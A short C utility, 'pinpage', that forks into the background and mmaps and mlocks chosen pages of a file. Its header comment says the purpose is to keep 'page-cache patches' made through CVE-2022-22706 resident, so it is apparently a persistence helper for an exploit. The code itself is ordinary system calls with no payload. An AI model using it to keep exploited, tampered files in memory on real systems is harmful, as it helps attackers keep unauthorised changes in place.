/*
 * pinpage - mmap+mlock file pages so page-cache patches (CVE-2022-22706)
 * survive memory pressure until this process exits.
 *
 * usage: pinpage <path> <file-offset-hex> [<file-offset-hex> ...]
 * Runs in the background after locking.
 */
#define _GNU_SOURCE
#define _FILE_OFFSET_BITS 64
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

int main(int argc, char **argv)
{
    if (argc < 3) { fprintf(stderr, "usage: %s <path> <off-hex>...\n", argv[0]); return 2; }
    int fd = open(argv[1], O_RDONLY);
    if (fd < 0) { perror("open"); return 1; }
    pid_t pid = fork();
    if (pid < 0) { perror("fork"); return 1; }
    if (pid > 0) { printf("pinpage: background pid %d\n", (int)pid); return 0; }
    setsid();
    int ok = 0;
    for (int i = 2; i < argc; i++) {
        unsigned long long off = strtoull(argv[i], NULL, 16) & ~0xFFFULL;
        void *p = mmap(NULL, 4096, PROT_READ, MAP_SHARED, fd, (off_t)off);
        if (p == MAP_FAILED) { fprintf(stderr, "pinpage: mmap %s @0x%llx: %s\n", argv[1], off, strerror(errno)); continue; }
        if (mlock(p, 4096) != 0) { fprintf(stderr, "pinpage: mlock @0x%llx: %s\n", off, strerror(errno)); continue; }
        ok++;
    }
    fprintf(stderr, "pinpage: locked %d/%d pages of %s\n", ok, argc - 2, argv[1]);
    for (;;) pause();
    return 0;
}
